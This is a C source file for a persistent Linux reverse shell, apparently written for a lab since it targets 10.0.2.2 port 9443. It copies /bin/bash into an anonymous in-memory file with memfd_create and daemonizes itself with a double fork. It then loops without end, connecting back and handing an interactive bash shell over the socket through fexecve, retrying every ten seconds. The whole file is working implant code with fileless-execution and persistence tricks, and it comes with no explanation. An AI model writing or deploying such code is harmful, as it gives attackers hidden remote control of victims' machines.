#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <signal.h>
#include <sys/stat.h>
#include <arpa/inet.h>
#include <sys/socket.h>

static volatile sig_atomic_t stop = 0;
static void on_sig(int s) { (void)s; stop = 1; }

static int my_memfd_create(const char *name, unsigned int flags)
{
    return syscall(SYS_memfd_create, name, flags);
}

static void backconnect_memfd(const char *ip, int port, int fd)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { perror("socket"); return; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port   = htons(port);
    if (inet_pton(AF_INET, ip, &addr.sin_addr) != 1) { close(s); return; }
    if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(s);
        return;
    }

    pid_t p = fork();
    if (p < 0) { perror("fork"); close(s); return; }

    if (p == 0) {
        dup2(s, 0); dup2(s, 1); dup2(s, 2);
        if (s > 2) close(s);

        if (lseek(fd, 0, SEEK_SET) == -1) _exit(127);

        char *argv[] = { "bash", "-i", NULL };
        char *envp[] = { NULL };
        fexecve(fd, argv, envp);
        _exit(127);
    }

    close(s);
    waitpid(p, NULL, 0);
}

static void daemonize(void)
{
    pid_t pid = fork();
    if (pid < 0) _exit(EXIT_FAILURE);
    if (pid > 0) _exit(EXIT_SUCCESS);        

    if (setsid() < 0) _exit(EXIT_FAILURE);   

    signal(SIGHUP, SIG_IGN);                 

    pid = fork();                            
    if (pid < 0) _exit(EXIT_FAILURE);
    if (pid > 0) _exit(EXIT_SUCCESS);

    umask(022);
    if (chdir("/") < 0) {  }

    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
        dup2(devnull, STDIN_FILENO);
        dup2(devnull, STDOUT_FILENO);
        dup2(devnull, STDERR_FILENO);
        if (devnull > 2) close(devnull);
    }
}

int main(void)
{
    signal(SIGINT,  on_sig);
    signal(SIGTERM, on_sig);

    int fd = my_memfd_create("bash", MFD_CLOEXEC);
    if (fd == -1) { perror("memfd_create"); return EXIT_FAILURE; }

    int src = open("/bin/bash", O_RDONLY);
    if (src == -1) { perror("open /bin/bash"); close(fd); return EXIT_FAILURE; }

    char buf[4096];
    ssize_t n;
    while ((n = read(src, buf, sizeof(buf))) > 0) {
        if (write(fd, buf, (size_t)n) != n) {
            perror("write"); close(src); close(fd); return EXIT_FAILURE;
        }
    }
    close(src);
    daemonize();

    while (!stop) {
        backconnect_memfd("10.0.2.2", 9443, fd);
        if (!stop) sleep(10);
    }

    close(fd);
    return 0;
}